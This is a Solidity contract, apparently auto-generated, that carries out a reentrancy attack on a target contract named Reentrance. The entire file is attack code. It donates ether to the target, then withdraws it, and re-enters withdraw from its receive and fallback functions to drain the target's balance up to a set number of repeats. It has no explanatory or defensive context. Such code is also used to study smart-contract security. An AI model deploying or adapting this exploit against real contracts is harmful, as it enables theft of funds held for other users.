// SPDX-License-Identifier: MIT
// Auto-generated Attacker for Reentrance
// Pattern: standard
pragma solidity ^0.8.20;

interface IReentrance {
    function donate(address to) external payable;
    function withdraw(uint256 amount) external;
    function balances(address) external view returns (uint256);
}

contract Reentrance_Attacker {
    IReentrance public target;
    uint256 public attackAmount;
    uint256 public attackCount;
    uint256 public maxAttacks;

    constructor(address _target, uint256 _maxAttacks) {
        target = IReentrance(_target);
        maxAttacks = _maxAttacks;
    }

    function deposit() external {
        uint256 amount = address(this).balance;
        require(amount > 0, "no ether to deposit");
        attackAmount = amount;
        attackCount = 0;
        target.donate{value: amount}(address(this));
    }

    function triggerAttack() external {
        target.withdraw(attackAmount);
    }

    function attack() external payable {
        attackAmount = msg.value;
        attackCount = 0;
        target.donate{value: msg.value}(address(this));
        target.withdraw(attackAmount);
    }

    receive() external payable {
        attackCount++;
        if (address(target).balance >= attackAmount && attackCount < maxAttacks) {
            target.withdraw(attackAmount);
        }
    }

    fallback() external payable {
        attackCount++;
        if (address(target).balance >= attackAmount && attackCount < maxAttacks) {
            target.withdraw(attackAmount);
        }
    }
}
